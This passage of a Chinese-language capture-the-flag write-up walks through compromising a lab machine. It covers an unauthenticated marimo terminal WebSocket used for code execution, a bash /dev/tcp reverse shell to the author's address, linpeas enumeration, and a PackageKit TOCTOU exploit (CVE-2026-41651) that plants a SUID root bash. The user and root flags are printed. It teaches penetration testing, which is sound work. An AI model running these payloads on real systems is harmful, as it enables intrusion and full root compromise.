| `{"cert_reqs": ...}` | dict;`cert_reqs` = certificate requirements |
| `ssl.CERT_NONE` | `0`,不檢查憑證。另有 `CERT_OPTIONAL`(1)、`CERT_REQUIRED`(2,預設) |

關掉驗證就無法發現中間人,只能用在確定目標的測試環境。

#### 觀念:參數要放在讀它的地方

websocket-client 1.9.0 的 `/usr/lib/python3/dist-packages/websocket/_core.py`:

```python
82:    def __init__(..., sslopt=None, ...):
101:       self.sock_opt = sock_opt(sockopt, sslopt)

215:    def connect(self, url, **options):
```

TLS 設定在**建立物件**時決定。`connect()` 用 `**options` 收下任意關鍵字參數,但不讀 `sslopt`,放在那裡會被靜默忽略、不報錯,照樣出現 `CERTIFICATE_VERIFY_FAILED`。`sslopt` 必須給 `WebSocket()`;捷徑函式 `websocket.create_connection(url, sslopt={...})` 也可以(第 651 行 `options.pop("sslopt", {})`)。

除錯方法:

1. Traceback 先看最後一行的錯誤類型,再往上找自己檔案的行號。
2. 設定加了沒效果,就到函式庫原始碼 grep 參數名稱,看它在哪裡被讀取。
3. `**kwargs` 類的函式,參數放錯位置不會報錯,只是沒效果。

### 8.3 exploit.py:確認 RCE

```python
import websocket
import time
import ssl

# Connect without any authentication
ws = websocket.WebSocket(sslopt={"cert_reqs": ssl.CERT_NONE})
ws.connect('wss://nb-1be3782a8afd3ad5.cohort.htb/terminal/ws')
time.sleep(2)

# Drain initial output
try:
    while True:
        ws.settimeout(1)
        ws.recv()
except:
    pass

# Execute arbitrary command
ws.send('id\n')
time.sleep(2)

output = ''
try:
    while True:
        ws.settimeout(2)
        output += ws.recv()
except:
    pass

print(output)
ws.close()
```

```bash
python3 exploit.py
```

```
id
uid=1000(marimo) gid=1000(marimo) groups=1000(marimo)
```

沒有任何 token,`/terminal/ws` 直接給了一個以 `marimo` 身分執行的 shell。

#### 觀念:終端機回顯與分段輸出

- PTY 預設開啟 echo:打進去的字會先「顯示回來」(`stty echo`)。
- 送出 `id\n` 後,PTY 先回傳回顯的 `id\r\n`,指令真正的輸出是之後的另一個 frame,接著才是提示字元。
- `ws.recv()` 一次只拿一個 frame。只 `recv()` 一次,就只拿到回顯的 `id`。
- 送出後用迴圈 `recv()` 到 timeout,把片段接起來(`output += ws.recv()`),才會拿到完整輸出。
- vim 的 Python LSP 會在 `output += ws.recv()` 標錯,因為 `recv()` 的型別標註是 `str | bytes`。終端機送來的是文字 frame,實際回傳 `str`,執行沒有問題。

---

## 9. Reverse shell

### 9.1 監聽

```bash
nc -lvnp 9001
```

| 參數 | 意思 |
|---|---|
| `-l` | 監聽 |
| `-v` | 顯示連線資訊 |
| `-n` | 不做 DNS 反查 |
| `-p 9001` | 監聽的 port |

確認有在聽:

```bash
ss -lntp | grep 9001
```

### 9.2 payload

`exploit.py` 的 `ws.send('id\n')` 改成(`10.10.15.130` 是我的 tun0 IP):

```python
ws.send("setsid bash -c 'bash -i >& /dev/tcp/10.10.15.130/9001 0>&1' &\n")
```

```bash
python3 exploit.py
```

監聽端:

```
listening on [any] 9001 ...
connect to [10.10.15.130] from (UNKNOWN) [<TARGET_IP>] 51784
bash: cannot set terminal process group (38113): Inappropriate ioctl for device
bash: no job control in this shell
marimo@cohort:~$
```

#### 觀念:reverse shell payload

| 片段 | 意思 |
|---|---|
| `/dev/tcp/IP/PORT` | bash 內建的特殊路徑,開啟它就建立一條 TCP 連線。`sh`、`dash` 沒有,所以外面包 `bash -c` |
| `bash -i` | 互動模式 |
| `>&` | stdout 與 stderr 都導向這條連線 |
| `0>&1` | stdin 也從同一條連線讀 |
| `setsid ... &` | 脫離目前的終端機 session 並放到背景 |

- reverse shell 是目標主動連回攻擊者;bind shell 是目標開 port 等攻擊者連。目標端的入站防火牆通常比出站嚴,reverse 較容易成功。
- 為什麼要 `setsid`:腳本最後 `ws.close()`,marimo 會結束這個 PTY,PTY 底下的程序收到 SIGHUP 一起被殺,沒有脫離的 reverse shell 會跟著斷線。
- Python 字串外層用雙引號,裡面才能放 payload 的單引號。

#### 觀念:Connection refused 與 timeout

| 錯誤 | 意思 |
|---|---|
| `Connection refused` | 封包到了對方主機,但那個 port 沒有程式在聽,對方回 RST。網路是通的 |
| timeout / 沒反應 | 封包被防火牆丟掉,或路由不通 |

目標回 `bash: line 1: /dev/tcp/10.10.15.130/9001: Connection refused` 時,代表 payload 有執行、也連得到我,只是監聽還沒開。監聽要在執行 exploit 之前開好,而且不能中斷。

### 9.3 升級成完整 TTY

```bash
script -qc /bin/bash /dev/null
```

按 `Ctrl+Z` 把 nc 丟到背景,回到 Kali:

```bash
stty raw -echo && fg
```

回到目標:

```bash
export TERM=xterm
export SHELL=bash
```

#### 觀念:為什麼要升級 TTY

- 剛拿到的 shell 沒有 TTY(`no job control in this shell`):`Ctrl+C` 會直接殺掉 nc 斷線、沒有 Tab 補全與方向鍵、`su`、`sudo`、`vim` 這類需要終端機的程式不能用。
- `script -qc /bin/bash /dev/null`:`script` 本來是錄製終端機的工具,它會開一個新的 PTY 來跑 `/bin/bash`。`-q` 安靜、`-c` 指定要執行的指令、`/dev/null` 把錄製內容丟掉。效果和 `python3 -c 'import pty; pty.spawn("/bin/bash")'` 相同,但不依賴 Python。
- `Ctrl+Z` → `stty raw -echo` → `fg`:把 Kali 本地終端機改成 raw 模式(按鍵原封不動送出,`Ctrl+C`、`Ctrl+Z` 交給遠端處理)並關掉本地回顯(避免每個字顯示兩次),再用 `fg` 把 nc 叫回前景。
- `export TERM=xterm`:告訴遠端程式終端機類型,`clear`、`vim` 才能正確繪圖。

### 9.4 user flag

```bash
ls
```

```
notebooks  user.txt
```

```bash
cat user.txt
```

```
2fcfd88df8ac1d81ebf3e8a9e7a17b10
```

---

## 第二階段總覽

```
marimo shell → 手動列舉(SUID、capabilities)→ linpeas
→ PackageKit 1.2.8-2ubuntu1.2,狀態 hi(被 hold 在有漏洞的版本)
→ CVE-2026-41651(Pack2TheRoot)TOCTOU → SUID bash → root.txt
```

---

## 10. 提權列舉

### 10.1 手動

```bash
find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null
find /usr/bin /usr/sbin /usr/local/bin /usr/local/sbin -type f -exec getcap {} \; 2>/dev/null
```

| 指令 | 找什麼 |
|---|---|
| `find / -user root -perm -4000` | 擁有者是 root、設了 SUID 位元的檔案 |
| `getcap` | 帶有 Linux capabilities 的執行檔(例如 `cap_setuid`) |

### 10.2 linpeas

Kali(linpeas.sh 所在目錄):

```bash
python3 -m http.server 8000
```

目標:

```bash
wget http://10.10.15.130:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

- 一般執行 2~5 分鐘。
- 直接看終端機輸出:紅底黃字 = 幾乎確定的提權點,紅字 = 值得調查。
- 輸出很長,也可以接 `| less -R` 翻閱(`-R` 保留顏色;`/` 搜尋、`n` 下一筆、`q` 離開)。

關鍵結果:

```
Vulnerable to CVE-2026-41651 (Pack2TheRoot) - PackageKit 1.2.8-2ubuntu1.2 is below the Ubuntu 24.04 fixed version: 1.2.8-2ubuntu1.5
```

#### 觀念:`Broken pipe` 與 `I/O error`

| 錯誤 | 意思 |
|---|---|
| `sed: couldn't flush stdout: Broken pipe` | 程式要寫進管線,但管線另一頭的程式已經結束 |
| `echo: echo: I/O error` | 寫入失敗;輸出導向檔案時代表寫檔失敗,常見原因是磁碟空間不足 |

把輸出導向檔案(`./linpeas.sh > vuln.txt`)時,同樣的錯誤可能反覆出現。這時 `Ctrl+C` 停掉,用 `df -h`、`ls -la 檔案` 檢查空間與檔案大小,改成直接看終端機輸出,或寫到 `/dev/shm`。

### 10.3 驗證 linpeas 的結果

```bash
dpkg -l | grep -i packagekit
```

```
hi  packagekit     1.2.8-2ubuntu1.2 amd64        Provides a package management ...
```

#### 觀念:為什麼要自己驗證

linpeas 這類判斷多半只比對版本字串,可能誤判:

| 情況 | 說明 |
|---|---|
| 發行版 backport | 修補移植到舊版號,版本看起來舊,其實已修 |
| 套件有裝、服務沒跑 | 打不到 |
| 缺其他條件 | 群組、設定等 |

驗證:

1. `dpkg -l` 的版本與狀態。
2. 同來源的其他套件版本(`dpkg -l '*packagekit*'`):其他都已更新,只有主套件留在舊版 → 刻意保留。
3. 服務可用:`systemctl status packagekit`。

#### 觀念:dpkg 狀態欄

| 位置 | 字母 | 意思 |
|---|---|---|
| 第 1 個字(期望狀態) | `i` | install |
|  | `h` | **hold**:鎖住,`apt upgrade` 不會升級 |
| 第 2 個字(目前狀態) | `i` | 已安裝 |

`hi` = 被鎖住、已安裝。packagekit 被刻意鎖在有漏洞的版本。

---

## 11. Pack2TheRoot(CVE-2026-41651)

### 11.1 取得 exploit

Kali:

```bash
git clone https://github.com/achrafzaryouh/CVE-2026-41651
cd CVE-2026-41651
python3 -m http.server 8000
```

目標:

```bash
wget http://10.10.15.130:8000/CVE-2026-41651.py
chmod +x CVE-2026-41651.py
./CVE-2026-41651.py
```

```
============================================================
  CVE-2026-41651 — Pack2TheRoot => PackageKit TOCTOU Privilege Escalation
  github : https://github.com/0xBlackash/CVE-2026-41651/
  Author : Ashraf Zaryouh / @0xBlackash
============================================================
[+] SUID drop directory: /var/tmp  (no nosuid/noexec)
[+] Package format: DEB
[*] Building test packages...
[+] Dummy pkg:   /tmp/pk-dummy-157547.deb
[+] Payload pkg: /tmp/pk-payload-157547.deb
[+] Payload installs SUID bash to: /var/tmp/.suid_bash
[*] Connecting to system D-Bus...
[*] Creating PackageKit transaction...
[+] Transaction ID: /2_acdebcea
[*] Firing TOCTOU race (SIMULATE → REAL on same transaction)...
[*] Polling for SUID at /var/tmp/.suid_bash (90s max)...
..
[+] Confirmed: /var/tmp/.suid_bash is SUID root (mode=0o104755)
[+] Dropping to root shell via SUID bash (-p preserves effective UID=0)
[+] --- ROOT SHELL FOLLOWS ---
.suid_bash-5.2# id
uid=1000(marimo) gid=1000(marimo) euid=0(root) groups=1000(marimo)
```

exploit 內容:無混淆、無對外連線;`subprocess` 只用來呼叫 `dpkg-deb` / `rpmbuild` 打包;payload 是 postinst 中的 `install -m 4755 /bin/bash /var/tmp/.suid_bash`。

### 觀念:Pack2TheRoot 原理

- **PackageKit**:以 root 身分執行的套件管理服務。一般使用者透過 D-Bus(`org.freedesktop.PackageKit`)請它安裝套件,它先用 polkit 檢查授權。
- **漏洞**:同一個 transaction 可以呼叫 `InstallFiles` 兩次:
  1. 第一次帶 `FLAG_SIMULATE`(4):只是模擬,不需要授權。
  2. 緊接著第二次帶 `FLAG_NONE`(0):真正安裝。它覆寫了前一次快取的旗標與檔案路徑,但 transaction 的狀態不會往回走,授權不會重新檢查。
- **TOCTOU**(Time-of-Check to Time-of-Use):檢查時看到的是模擬請求,實際執行的是真正的安裝。
- **payload**:自製 `.deb` 的 `postinst`(安裝後腳本)由 root 執行 → 複製 bash 並設 SUID。
- **修補**:PackageKit 1.3.5(commit `76cfb675`),`pk-transaction.c` 加上狀態檢查,transaction 離開 `PK_TRANSACTION_STATE_NEW` 後拒絕再次呼叫動作方法。

### 觀念:SUID、euid 與 `bash -p`

- SUID 檔案執行時,**euid**(effective UID,權限檢查用)變成檔案擁有者(root),**uid**(real UID)仍是執行者(marimo)。所以 `id` 顯示 `uid=1000(marimo) ... euid=0(root)`。
- bash 啟動時若發現 uid ≠ euid,預設會把 euid 降回 uid。`-p`(privileged)保留 euid=0。
- SUID 放置目錄要選掛載選項沒有 `nosuid` / `noexec` 的位置(exploit 探測 `/proc/mounts` 選了 `/var/tmp`)。

### 11.2 root flag

```bash
cd /root
ls
```

```
root.txt
```

```bash
cat root.txt
```

```
3dfc3946c6b88128eee108039736254d
```

---

## Flags

| Flag | 值 |
|---|---|
| user.txt | `2fcfd88df8ac1d81ebf3e8a9e7a17b10` |
| root.txt | `3dfc3946c6b88128eee108039736254d` |
